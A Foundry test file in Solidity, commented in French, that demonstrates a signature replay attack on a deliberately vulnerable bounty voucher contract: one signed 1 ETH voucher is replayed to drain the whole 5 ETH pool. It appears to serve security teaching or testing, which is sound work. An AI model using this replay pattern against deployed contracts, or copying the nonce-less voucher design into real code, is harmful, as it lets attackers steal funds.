// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "forge-std/Test.sol";
import {BountyVoucherPayout} from "../../src/vulnerable/BountyVoucherPayout.sol";

contract SignatureReplayVulnerableTest is Test {
    BountyVoucherPayout payout;

    uint256 companyKey = 0xA11CE;          // cle de TEST, sans aucune valeur
    address company;
    address alice = makeAddr("alice");

    function setUp() public {
        company = vm.addr(companyKey);
        payout = new BountyVoucherPayout(company);

        vm.deal(company, 10 ether);
        vm.prank(company);
        payout.fund{value: 5 ether}();     // cagnotte : 5 ETH (argent d'autres hackers inclus)
    }

    function test_replayDrainsContract() public {
        // L'entreprise signe UN bon de 1 ETH pour Alice
        bytes32 digest = payout.voucherDigest(alice, 1 ether);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(companyKey, digest);

        // Alice presente le bon : paiement legitime
        payout.claim(alice, 1 ether, v, r, s);
        assertEq(alice.balance, 1 ether);

        // Alice REJOUE la meme signature 4 fois
        for (uint256 i = 0; i < 4; i++) {
            payout.claim(alice, 1 ether, v, r, s);
        }

        console.log("Alice a recu (ETH):", alice.balance / 1 ether);
        console.log("Contrat restant (ETH):", address(payout).balance / 1 ether);

        // Un seul bon a ete signe, mais tout est vide : 5 ETH pour 1 ETH autorise
        assertEq(alice.balance, 5 ether);
        assertEq(address(payout).balance, 0);
    }
}


